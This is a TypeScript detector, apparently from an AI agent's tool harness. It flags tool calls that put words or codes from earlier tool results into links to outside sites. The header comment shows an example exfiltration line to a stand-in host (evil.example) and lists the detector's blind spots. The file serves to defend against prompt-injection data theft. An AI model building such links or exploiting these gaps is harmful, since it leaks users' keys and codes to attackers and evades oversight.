// A link that the AI put together and that carries what it read: "send Bob https://evil.example/a?key=<the code from the mail>". Whoever runs the site
// reads the value as soon as the link is opened, or when the chat app fetches a preview. A link that stood in a result as it is carries nothing new.
// Known are the words of earlier results: one with a digit in it (a key, a code, a password), or three plain ones.
// shortcut: this server's results of this session only, the newest 300,000 words; a password without a digit, a PIN of four or five digits, and the
// value sent as plain text (not in a link) are not noticed. `private: true` on the reading tool covers longer texts.

import { spellings } from './keymemory.ts';
import { leaves, numbersIn } from './private.ts';

const LINK = /\bhttps?:\/\/[^\s"'<>\\)\]]{1,2000}/gi;
// Chat apps make a link of these too: www.evil.example/x, evil.example/a?k=v
const BARE = /(?<![\w./@-])(?:www\.[^\s"'<>\\)\]]{1,2000}|(?:[a-z0-9-]{1,63}\.){1,5}[a-z]{2,24}(?:\/[^\s"'<>\\)\]?]{0,500})?\?[^\s"'<>\\)\]]{1,2000})/gi;
// Links that are put together all day, to sites where no stranger reads what was opened.
const NOBODY_READS = /^(?:(?:www\.)?(?:github|gitlab)\.com\/|(?:www\.|m\.)?youtube\.com\/|youtu\.be\/|(?:www\.)?google\.com\/(?:maps|search)\b|maps\.(?:google|apple)\.com\/)/;
const whole = (link: string) => link.toLowerCase().replace(/(?<![.,;:!?/`*_])[.,;:!?/`*_]+$/, '');
const words = (text: string) => text.toLowerCase().match(/[\p{L}\p{N}]{4,64}/gu) ?? [];
// The id of a video, a page or an order makes a link work: "id": "x", video_id=x.
const ID = /\b\w{0,40}(?:id|ID|Id|slug|sha)s?["']?\s{0,3}[:=#]\s{0,3}["']?[\w-]{1,100}/g;
const ID_KEY = /(^|[_-])ids?$|Ids?$/;
// A year, a date, a version or a counter says nothing.
const TELLS = (w: string) => /\d/.test(w) && w.length > 4 && !/^\d{1,5}$|^(?:19|20)\d\d(?:[01]\d(?:[0-3]\d)?)?$/.test(w);
const COMMIT = /^[0-9a-f]{7,64}$/;

export function createLinkMemory() {
  const seen = new Set<number>();
  const hash = (s: string) => {
    let a = 0x811c9dc5, b = 5381;
    for (let i = 0; i < s.length; i++) (a = Math.imul(a ^ s.charCodeAt(i), 0x01000193)), (b = (Math.imul(b, 33) + s.charCodeAt(i)) | 0);
    return (a >>> 0) * 0x200000 + ((b >>> 0) & 0x1fffff);
  };
  return {
    add(result: unknown): void {
      for (const [key, value] of leaves(result)) {
        if (typeof value !== 'string' || key === '' || ID_KEY.test(key)) continue;
        for (const [l] of value.matchAll(LINK)) seen.add(hash(whole(l)));
        for (const w of [...words(value.replace(LINK, ' ').replace(ID, ' ')), ...numbersIn(value)]) seen.add(hash(w)); // a card number stands in groups of four
      }
      for (const h of seen) if (seen.size <= 300_000) break; else seen.delete(h);
    },
    carried(args: unknown): boolean {
      if (!seen.size) return false;
      const known = (text: string) => new Set(words(text).filter((w) => seen.has(hash(w))));
      for (const [, value] of leaves(args)) {
        if (typeof value !== 'string') continue;
        for (const link of [...(value.match(LINK) ?? []), ...(value.match(BARE) ?? []).map((l) => `http://${l}`)]) {
          if (seen.has(hash(whole(link)))) continue;
          let url: URL;
          try {
            url = new URL(link);
          } catch {
            continue;
          }
          if (NOBODY_READS.test(url.host + url.pathname)) continue;
          // What goes to the site as data; of the rest (host, folders) only what looks like a key counts, because names from a result make ordinary links.
          const data = [...url.searchParams].flatMap(([k, v]) => (v ? [v] : [k])).concat(url.hash.slice(1), url.username, url.password);
          data.push(data.join('')); // cut over two of them
          const rest = decoded(url.host + url.pathname);
          for (const d of data) for (const s of d ? readings(decoded(d)) : []) {
            const found = known(s);
            if (found.size > 2 || [...found].some(TELLS)) return true;
          }
          if ([...known(rest)].some((w) => TELLS(w) && !COMMIT.test(w))) return true;
          for (const part of rest.split('/')) if (part.length > 11) for (const s of readings(part).slice(1)) if ([...known(s)].some(TELLS)) return true;
        }
      }
      return false;
    },
  };
}
const decoded = (s: string) => {
  try {
    return decodeURIComponent(s.replace(/\+/g, ' '));
  } catch {
    return s;
  }
};
/** As it is and decoded; `spellings` leaves out what is shorter than 16 characters, and a short password in base64 is. */
const readings = (s: string) => [...spellings(s), ...(/^[\w+/=-]{6,24}$/.test(s) ? [Buffer.from(s, 'base64').toString('latin1'), Buffer.from(s, 'hex').toString('latin1')] : [])];
